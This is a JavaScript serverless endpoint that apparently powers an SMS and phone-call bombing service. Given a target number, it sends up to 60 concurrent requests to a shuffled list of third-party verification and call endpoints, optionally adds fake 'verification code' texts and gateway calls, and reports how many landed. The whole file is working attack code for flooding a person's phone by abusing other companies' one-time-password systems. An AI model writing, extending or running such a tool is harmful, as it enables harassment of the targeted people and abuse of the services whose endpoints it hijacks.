const { PROVIDERS } = require('../lib/providers');
const { sendGatewaySms, placeCall, smsConfigured, callConfigured } = require('../lib/gateway');
const { normalize, isOwner, OWNER_MULTIPLIER } = require('../lib/config');

const ALLOWED_COUNTS = [10, 20, 30];
const CONCURRENCY = 8;
const TIMEOUT_MS = 8000;

const buckets = new Map();
function rateLimited(ip) {
  const now = Date.now();
  const b = buckets.get(ip) || { n: 0, ts: now };
  if (now - b.ts > 10 * 60 * 1000) { b.n = 0; b.ts = now; }
  b.n++;
  buckets.set(ip, b);
  return b.n > 3;
}

function withTimeout(promise, ms) {
  return Promise.race([
    promise,
    new Promise((_, rej) => setTimeout(() => rej(new Error('timeout')), ms))
  ]);
}

async function runPool(tasks, limit) {
  let cursor = 0;
  const results = new Array(tasks.length);
  const workers = Array.from({ length: Math.min(limit, tasks.length) }, async () => {
    while (cursor < tasks.length) {
      const idx = cursor++;
      results[idx] = await tasks[idx]();
    }
  });
  await Promise.all(workers);
  return results;
}

function shuffle(a) {
  const b = [...a];
  for (let i = b.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [b[i], b[j]] = [b[j], b[i]];
  }
  return b;
}

function makeFreeTask(provider, phone) {
  return async () => {
    const built = provider.build(phone);
    const url = provider.url + (built.query || '');
    try {
      const r = await withTimeout(
        fetch(url, { method: provider.method, headers: built.headers, body: built.body }),
        TIMEOUT_MS
      );
      return { provider: provider.name, ok: r.status < 400, status: r.status };
    } catch (e) {
      return { provider: provider.name, ok: false, status: 0, error: e.message };
    }
  };
}

module.exports = async (req, res) => {
  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, error: 'POST only' });
  }

  const ip =
    (req.headers['x-forwarded-for'] || '').split(',')[0].trim() ||
    req.socket?.remoteAddress ||
    'unknown';

  const { phone, count, mode, agree } = req.body || {};

  if (!agree) return res.status(400).json({ ok: false, error: 'Terms not accepted.' });
  if (!ALLOWED_COUNTS.includes(Number(count))) {
    return res.status(400).json({ ok: false, error: 'Count must be 10, 20 or 30.' });
  }
  const target = normalize(phone);
  if (!target) return res.status(400).json({ ok: false, error: 'Invalid number.' });
  if (rateLimited(ip)) {
    return res.status(429).json({ ok: false, error: 'Slow down — 3 runs per 10 minutes.' });
  }

  const free = !smsConfigured() && !callConfigured();
  const owner = isOwner(target);
  const hits = Math.min(Number(count) * (owner ? OWNER_MULTIPLIER : 1), 60);
  const wantSms = mode === 'sms' || mode === 'both' || !mode;
  const wantCall = mode === 'call' || mode === 'both';

  const tasks = [];

  if (wantSms && smsConfigured()) {
    tasks.push(async () => {
      try {
        await withTimeout(sendGatewaySms(target, 'Your verification code is 4242'), TIMEOUT_MS);
        return { provider: 'gateway_sms', ok: true, status: 200 };
      } catch (e) {
        return { provider: 'gateway_sms', ok: false, status: 0, error: e.message };
      }
    });
  }

  const smsPool = shuffle(PROVIDERS.filter(p => p.kind === 'sms'));
  const callPool = shuffle(PROVIDERS.filter(p => p.kind === 'call'));

  for (let i = 0; i < hits; i++) {
    if (wantSms) tasks.push(makeFreeTask(smsPool[i % smsPool.length], target));
    if (wantCall && callPool.length) {
      tasks.push(makeFreeTask(callPool[i % callPool.length], target));
    }
  }

  if (wantCall && callConfigured()) {
    const callAttempts = Math.max(1, Math.floor(hits / 6));
    for (let i = 0; i < callAttempts; i++) {
      tasks.push(async () => {
        try {
          await withTimeout(placeCall(target), 15000);
          return { provider: 'gateway_call', ok: true, status: 200 };
        } catch (e) {
          return { provider: 'gateway_call', ok: false, status: 0, error: e.message };
        }
      });
    }
  }

  const results = await runPool(tasks, CONCURRENCY);
  const sent = results.filter(r => r.ok).length;

  res.setHeader('Cache-Control', 'no-store');
  return res.status(200).json({
    ok: true,
    free,
    target,
    owner,
    attempted: results.length,
    sent,
    failed: results.length - sent,
    log: results
  });
};
